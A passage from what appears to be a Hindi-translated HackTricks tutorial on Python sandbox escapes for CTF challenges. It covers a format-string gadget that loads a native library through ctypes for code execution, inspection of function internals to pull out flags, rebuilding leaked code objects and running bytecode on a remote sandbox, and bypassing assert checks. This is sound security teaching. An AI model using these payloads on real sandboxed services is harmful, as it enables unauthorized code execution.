हालाँकि, `[]` का इस्तेमाल संभव है। इसलिए, अगर किसी आम पायथन लाइब्रेरी में ऐसा **`__getitem__`** या **`__getattr__`** मेथड है जो मनमाना कोड चलाता है, तो RCE पाने के लिए उसका दुरुपयोग किया जा सकता है।

पायथन में ऐसे गैजेट की तलाश करते हुए, राइटअप में यह [**GitHub खोज क्वेरी**](https://github.com/search?q=repo%3Apython%2Fcpython+%2Fdef+%28__getitem__%7C__getattr__%29%2F+path%3ALib%2F+-path%3ALib%2Ftest%2F&type=code) सुझाई गई है। उन्हें यह [एक](https://github.com/python/cpython/blob/43303e362e3a7e2d96747d881021a14c7f7e3d0b/Lib/ctypes/__init__.py#L463) मिला:

```python
class LibraryLoader(object):
    def __init__(self, dlltype):
        self._dlltype = dlltype

    def __getattr__(self, name):
        if name[0] == '_':
            raise AttributeError(name)
        try:
            dll = self._dlltype(name)
        except OSError:
            raise AttributeError(name)
        setattr(self, name, dll)
        return dll

    def __getitem__(self, name):
        return getattr(self, name)

cdll = LibraryLoader(CDLL)
pydll = LibraryLoader(PyDLL)
```

यह गैजेट **डिस्क से लाइब्रेरी लोड** करने देता है। इसलिए, सही ढंग से कंपाइल की गई लाइब्रेरी को हमले वाले सर्वर पर लोड करने के लिए उसे किसी तरह **लिखना या अपलोड करना** ज़रूरी है।

```python
'{i.find.__globals__[so].mapperlib.sys.modules[ctypes].cdll[/path/to/file]}'
```

यह चुनौती वास्तव में सर्वर की एक दूसरी भेद्यता का दुरुपयोग करती है, जो सर्वर की डिस्क पर मनमानी फ़ाइलें बनाने देती है।

## <span class="translation-source-anchor" id="dissecting-python-objects"></span>Python ऑब्जेक्ट्स का विश्लेषण

> [!TIP]
> अगर आप **Python बाइटकोड** के बारे में गहराई से **जानना** चाहते हैं, तो इस विषय पर यह **शानदार** पोस्ट पढ़ें: [**https://towardsdatascience.com/understanding-python-bytecode-e7edaae8734d**](https://towardsdatascience.com/understanding-python-bytecode-e7edaae8734d)

कुछ CTF में आपको उस **कस्टम फ़ंक्शन का नाम दिया जा सकता है जिसमें फ़्लैग मौजूद है** , और उसे निकालने के लिए आपको उस **फ़ंक्शन** के **आंतरिक विवरण** देखने होंगे।

यह निरीक्षण करने वाला फ़ंक्शन है:

```python
def get_flag(some_input):
    var1=1
    var2="secretcode"
    var3=["some","array"]
    if some_input == var2:
        return "THIS-IS-THE-FALG!"
    else:
        return "Nope"
```

#### <span class="translation-source-anchor" id="dir"></span>निर्देशिका

```python
dir() #General dir() to find what we have loaded
['__builtins__', '__doc__', '__name__', '__package__', 'b', 'bytecode', 'code', 'codeobj', 'consts', 'dis', 'filename', 'foo', 'get_flag', 'names', 'read', 'x']
dir(get_flag) #Get info tof the function
['__call__', '__class__', '__closure__', '__code__', '__defaults__', '__delattr__', '__dict__', '__doc__', '__format__', '__get__', '__getattribute__', '__globals__', '__hash__', '__init__', '__module__', '__name__', '__new__', '__reduce__', '__reduce_ex__', '__repr__', '__setattr__', '__sizeof__', '__str__', '__subclasshook__', 'func_closure', 'func_code', 'func_defaults', 'func_dict', 'func_doc', 'func_globals', 'func_name']
```

#### <span class="translation-source-anchor" id="globals"></span>वैश्विक

`__globals__` और `func_globals` (समान) वैश्विक परिवेश प्राप्त करते हैं। उदाहरण में आप कुछ इंपोर्ट किए गए मॉड्यूल, कुछ वैश्विक वेरिएबल और उनमें घोषित उनकी सामग्री देख सकते हैं:

```python
get_flag.func_globals
get_flag.__globals__
{'b': 3, 'names': ('open', 'read'), '__builtins__': <module '__builtin__' (built-in)>, 'codeobj': <code object <module> at 0x7f58c00b26b0, file "noname", line 1>, 'get_flag': <function get_flag at 0x7f58c00b27d0>, 'filename': './poc.py', '__package__': None, 'read': <function read at 0x7f58c00b23d0>, 'code': <type 'code'>, 'bytecode': 't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S', 'consts': (None, './poc.py', 'r'), 'x': <unbound method catch_warnings.__init__>, '__name__': '__main__', 'foo': <function foo at 0x7f58c020eb50>, '__doc__': None, 'dis': <module 'dis' from '/usr/lib/python2.7/dis.pyc'>}

#If you have access to some variable value
CustomClassObject.__class__.__init__.__globals__
```

[**ग्लोबल्स प्राप्त करने के और तरीके यहाँ देखें**](#globals-and-locals)

### <span class="translation-source-anchor" id="accessing-the-function-code"></span>**फ़ंक्शन के कोड तक पहुँचना**

**`__code__`** और `func_code`: फ़ंक्शन की इस **विशेषता** तक **पहुँचकर** आप फ़ंक्शन का **कोड ऑब्जेक्ट प्राप्त** कर सकते हैं।

```python
# In our current example
get_flag.__code__
<code object get_flag at 0x7f9ca0133270, file "<stdin>", line 1

# Compiling some python code
compile("print(5)", "", "single")
<code object <module> at 0x7f9ca01330c0, file "", line 1>

#Get the attributes of the code object
dir(get_flag.__code__)
['__class__', '__cmp__', '__delattr__', '__doc__', '__eq__', '__format__', '__ge__', '__getattribute__', '__gt__', '__hash__', '__init__', '__le__', '__lt__', '__ne__', '__new__', '__reduce__', '__reduce_ex__', '__repr__', '__setattr__', '__sizeof__', '__str__', '__subclasshook__', 'co_argcount', 'co_cellvars', 'co_code', 'co_consts', 'co_filename', 'co_firstlineno', 'co_flags', 'co_freevars', 'co_lnotab', 'co_name', 'co_names', 'co_nlocals', 'co_stacksize', 'co_varnames']
```

### <span class="translation-source-anchor" id="getting-code-information"></span>कोड की जानकारी प्राप्त करना

```python
# Another example
s = '''
a = 5
b = 'text'
def f(x):
    return x
f(5)
'''
c=compile(s, "", "exec")

# __doc__: Get the description of the function, if any
print.__doc__

# co_consts: Constants
get_flag.__code__.co_consts
(None, 1, 'secretcode', 'some', 'array', 'THIS-IS-THE-FALG!', 'Nope')

c.co_consts #Remember that the exec mode in compile() generates a bytecode that finally returns None.
(5, 'text', <code object f at 0x7f9ca0133540, file "", line 4>, 'f', None

# co_names: Names used by the bytecode which can be global variables, functions, and classes or also attributes loaded from objects.
get_flag.__code__.co_names
()

c.co_names
('a', 'b', 'f')


#co_varnames: Local names used by the bytecode (arguments first, then the local variables)
get_flag.__code__.co_varnames
('some_input', 'var1', 'var2', 'var3')

#co_cellvars: Nonlocal variables These are the local variables of a function accessed by its inner functions.
get_flag.__code__.co_cellvars
()

#co_freevars: Free variables are the local variables of an outer function which are accessed by its inner function.
get_flag.__code__.co_freevars
()

#Get bytecode
get_flag.__code__.co_code
'd\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S'
```

### <span class="translation-source-anchor" id="disassembly-a-function"></span>**किसी फ़ंक्शन को डिसअसेंबल करना**

```python
import dis
dis.dis(get_flag)
  2           0 LOAD_CONST               1 (1)
              3 STORE_FAST               1 (var1)

  3           6 LOAD_CONST               2 ('secretcode')
              9 STORE_FAST               2 (var2)

  4          12 LOAD_CONST               3 ('some')
             15 LOAD_CONST               4 ('array')
             18 BUILD_LIST               2
             21 STORE_FAST               3 (var3)

  5          24 LOAD_FAST                0 (some_input)
             27 LOAD_FAST                2 (var2)
             30 COMPARE_OP               2 (==)
             33 POP_JUMP_IF_FALSE       40

  6          36 LOAD_CONST               5 ('THIS-IS-THE-FLAG!')
             39 RETURN_VALUE

  8     >>   40 LOAD_CONST               6 ('Nope')
             43 RETURN_VALUE
             44 LOAD_CONST               0 (None)
             47 RETURN_VALUE
```

ध्यान दें कि **अगर आप Python सैंडबॉक्स में `dis` इंपोर्ट नहीं कर सकते** , तो आप फ़ंक्शन का **बाइटकोड** (`get_flag.func_code.co_code`) प्राप्त करके उसे स्थानीय रूप से **डिसअसेंबल** कर सकते हैं। लोड किए जा रहे वेरिएबल की सामग्री आपको दिखाई नहीं देगी (`LOAD_CONST`), लेकिन आप उनका अनुमान (`get_flag.func_code.co_consts`) से लगा सकते हैं, क्योंकि `LOAD_CONST` लोड किए जा रहे वेरिएबल का ऑफ़सेट भी बताता है।

```python
dis.dis('d\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S')
          0 LOAD_CONST          1 (1)
          3 STORE_FAST          1 (1)
          6 LOAD_CONST          2 (2)
          9 STORE_FAST          2 (2)
         12 LOAD_CONST          3 (3)
         15 LOAD_CONST          4 (4)
         18 BUILD_LIST          2
         21 STORE_FAST          3 (3)
         24 LOAD_FAST           0 (0)
         27 LOAD_FAST           2 (2)
         30 COMPARE_OP          2 (==)
         33 POP_JUMP_IF_FALSE    40
         36 LOAD_CONST          5 (5)
         39 RETURN_VALUE
    >>   40 LOAD_CONST          6 (6)
         43 RETURN_VALUE
         44 LOAD_CONST          0 (0)
         47 RETURN_VALUE
```

## <span class="translation-source-anchor" id="compiling-python"></span>Python को कंपाइल करना

अब कल्पना करें कि आप किसी तरह **उस फ़ंक्शन की जानकारी डंप कर सकते हैं जिसे आप चला नहीं सकते** , लेकिन आपको उसे **चलाना** **ज़रूरी** है।\
जैसे कि नीचे दिए गए उदाहरण में, आप उस फ़ंक्शन के **कोड ऑब्जेक्ट तक पहुँच सकते हैं** , लेकिन डिसअसेंबली को केवल पढ़कर आपको **यह नहीं पता चलता कि फ़्लैग की गणना कैसे करें** (_मान लें कि `calc_flag` फ़ंक्शन इससे अधिक जटिल है_)।<sup>[[3]](#references)</sup>

```python
def get_flag(some_input):
    var1=1
    var2="secretcode"
    var3=["some","array"]
    def calc_flag(flag_rot2):
        return ''.join(chr(ord(c)-2) for c in flag_rot2)
    if some_input == var2:
        return calc_flag("VjkuKuVjgHnci")
    else:
        return "Nope"
```

### <span class="translation-source-anchor" id="creating-the-code-object"></span>कोड ऑब्जेक्ट बनाना

सबसे पहले, हमें यह जानना होगा कि **कोड ऑब्जेक्ट कैसे बनाया और चलाया जाए** , ताकि हम लीक हुए फ़ंक्शन को चलाने के लिए एक कोड ऑब्जेक्ट बना सकें:

```python
code_type = type((lambda: None).__code__)
# Check the following hint if you get an error in calling this
code_obj = code_type(co_argcount, co_kwonlyargcount,
               co_nlocals, co_stacksize, co_flags,
               co_code, co_consts, co_names,
               co_varnames, co_filename, co_name,
               co_firstlineno, co_lnotab, freevars=None,
               cellvars=None)

# Execution
eval(code_obj) #Execute as a whole script

# If you have the code of a function, execute it
mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
```

> [!TIP]
> Python संस्करण के आधार पर, `code_type` के **पैरामीटर** का **क्रम अलग-अलग** हो सकता है। आप जिस Python संस्करण का इस्तेमाल कर रहे हैं, उसमें पैरामीटर का क्रम जानने का सबसे अच्छा तरीका यह चलाना है:
>
> ```
> import types
> types.CodeType.__doc__
> 'code(argcount, posonlyargcount, kwonlyargcount, nlocals, stacksize,\n      flags, codestring, constants, names, varnames, filename, name,\n      firstlineno, lnotab[, freevars[, cellvars]])\n\nCreate a code object.  Not for the faint of heart.'
> ```

### <span class="translation-source-anchor" id="recreating-a-leaked-function"></span>लीक हुए फ़ंक्शन को फिर से बनाना

> [!WARNING]
> अगले उदाहरण में, हम फ़ंक्शन को फिर से बनाने के लिए आवश्यक सारा डेटा सीधे फ़ंक्शन के कोड ऑब्जेक्ट से लेंगे। एक **वास्तविक उदाहरण** में, फ़ंक्शन को निष्पादित करने के लिए सभी **मान** **`code_type`** वही हैं जिन्हें **आपको लीक करना होगा**।

```python
fc = get_flag.__code__
# In a real situation the values like fc.co_argcount are the ones you need to leak
code_obj = code_type(fc.co_argcount, fc.co_kwonlyargcount, fc.co_nlocals, fc.co_stacksize, fc.co_flags, fc.co_code, fc.co_consts, fc.co_names, fc.co_varnames, fc.co_filename, fc.co_name, fc.co_firstlineno, fc.co_lnotab, cellvars=fc.co_cellvars, freevars=fc.co_freevars)

mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
#ThisIsTheFlag
```

### <span class="translation-source-anchor" id="bypass-defenses"></span>रक्षा उपायों को दरकिनार करना

इस पोस्ट की शुरुआत के पिछले उदाहरणों में, आप देख सकते हैं कि **`compile` फ़ंक्शन का उपयोग करके कोई भी Python कोड कैसे निष्पादित किया जाता है**। यह दिलचस्प है, क्योंकि आप लूप और बाकी सब कुछ सहित **एक ही पंक्ति** में **पूरी स्क्रिप्ट निष्पादित** कर सकते हैं (और **`exec`** का उपयोग करके भी ऐसा कर सकते हैं)।\
ख़ैर, कभी-कभी स्थानीय मशीन पर **कंपाइल किया हुआ ऑब्जेक्ट** **बनाना** और उसे **CTF मशीन** पर निष्पादित करना उपयोगी हो सकता है (उदाहरण के लिए, क्योंकि CTF में हमारे पास `compiled` फ़ंक्शन नहीं है)।

उदाहरण के लिए, आइए _./poc.py_ को पढ़ने वाला फ़ंक्शन मैन्युअल रूप से कंपाइल करके निष्पादित करें:

```python
#Locally
def read():
    return open("./poc.py",'r').read()

read.__code__.co_code
't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
```

```python
#On Remote
function_type = type(lambda: None)
code_type = type((lambda: None).__code__) #Get <type 'type'>
consts = (None, "./poc.py", 'r')
bytecode = 't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
names = ('open','read')

# And execute it using eval/exec
eval(code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ()))

#You could also execute it directly
mydict = {}
mydict['__builtins__'] = __builtins__
codeobj = code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ())
function_type(codeobj, mydict, None, None, None)()
```

अगर आप `eval` या `exec` तक पहुँच नहीं सकते, तो आप एक **उचित फ़ंक्शन** बना सकते हैं, लेकिन उसे सीधे कॉल करने पर आमतौर पर यह त्रुटि मिलेगी: _प्रतिबंधित मोड में कंस्ट्रक्टर उपलब्ध नहीं है_। इसलिए आपको **प्रतिबंधित वातावरण से बाहर मौजूद ऐसे फ़ंक्शन की ज़रूरत है जो इस फ़ंक्शन को कॉल कर सके।**

```python
#Compile a regular print
ftype = type(lambda: None)
ctype = type((lambda: None).func_code)
f = ftype(ctype(1, 1, 1, 67, '|\x00\x00GHd\x00\x00S', (None,), (), ('s',), 'stdin', 'f', 1, ''), {})
f(42)
```

## <span class="translation-source-anchor" id="decompiling-compiled-python"></span>कंपाइल किए गए Python को डीकंपाइल करना

[**https://www.decompiler.com/**](https://www.decompiler.com) जैसे टूल का उपयोग करके दिए गए कंपाइल किए गए Python कोड को **डीकंपाइल** किया जा सकता है।

**यह ट्यूटोरियल देखें**:


{{#ref}}
../../basic-forensic-methodology/specific-software-file-type-tricks/.pyc.md
{{#endref}}

## <span class="translation-source-anchor" id="misc-python"></span>Python की विविध बातें

### <span class="translation-source-anchor" id="assert"></span>पुष्टि करें

`-O` पैरामीटर के साथ ऑप्टिमाइज़ेशन में निष्पादित Python, assert स्टेटमेंट और **debug** के मान पर निर्भर किसी भी कोड को हटा देगा।\
इसलिए, नीचे दिए गए जैसे चेक:<sup>[[6]](#references)</sup>

```python
def check_permission(super_user):
    try:
        assert(super_user)
        print("\nYou are a super user\n")
    except AssertionError:
        print(f"\nNot a Super User!!!\n")
```

दरकिनार कर दिए जाएँगे

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Pyjail](https://lbarman.ch/blog/pyjail/)
- [2] [पायथन सैंडबॉक्स से बच निकलना - CTF विकि](https://ctf-wiki.github.io/ctf-wiki/pwn/linux/sandbox/python-sandbox-escape/)
- [3] [Python sandbox से बच निकलना (NdH 2013 क्वालिफ़ायर writeup)](https://blog.delroth.net/2013/03/escaping-a-python-sandbox-ndh-2013-quals-writeup/)
- [4] [Python 'sandbox' से बच निकलना](https://gynvael.coldwind.pl/n/python_sandbox_escape)
- [5] [Eval वास्तव में ख़तरनाक है](https://nedbatchelder.com/blog/201206/eval_really_is_dangerous.html)
- [6] [Assertions आपको कैसे हैक करवा सकते हैं](https://infosecwriteups.com/how-assertions-can-get-you-hacked-da22c84fb8f6)
- [7] [CVE-2023-33733 (ReportLab rl_safe_eval अभिव्यक्ति मूल्यांकन RCE) – NVD](https://nvd.nist.gov/vuln/detail/cve-2023-33733)
- [8] [c53elyas/CVE-2023-33733 PoC और write-up](https://github.com/c53elyas/CVE-2023-33733)
- [9] [0xdf: University (HTB) – RCE हासिल करने के लिए xhtml2pdf/ReportLab CVE-2023-33733 का शोषण](https://0xdf.gitlab.io/2025/08/09/htb-university.html)
- [10] [0xdf: HTB Interpreter – Mirth Connect XStream RCE, Mirth हैश क्रैकिंग, और Flask f-string eval से विशेषाधिकार बढ़ाना](https://0xdf.gitlab.io/2026/05/30/htb-interpreter.html)
- [11] [SECCON CTF 2022 क्वाल्स: लेखक के समाधान (अंग्रेज़ी)](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy)
- [12] [LLM RCE का विश्लेषण - CyberArk Threat Research Blog](https://www.cyberark.com/resources/threat-research-blog/anatomy-of-an-llm-rce)
- [13] [BuckeyeCTF 2024 लेखक के समाधान](https://corgi.rip/posts/buckeye-writeups/)
- [14] [GeeksforGeeks – Python में str.format() की भेद्यता](https://www.geeksforgeeks.org/vulnerability-in-str-format-in-python/)
- [15] [ur4ndom – GCTF 2022 ट्रीबॉक्स](https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/)
- [16] [checkoway.net - विचार - Pickle](https://checkoway.net/musings/pickle)
- [17] [AWS MCP Python सैंडबॉक्स को तोड़ना](https://xplo1t-sec.github.io/posts/breaking-the-aws-mcp-python-sandbox/)
- [18] [PEP 634 - संरचनात्मक पैटर्न मिलान: विनिर्देश](https://peps.python.org/pep-0634/#class-patterns)
- [19] [Python दस्तावेज़ीकरण - अंतर्निहित फ़ंक्शन: `eval()` और `str()`](https://docs.python.org/3/library/functions.html)

{{#include ../../../banners/hacktricks-training.md}}
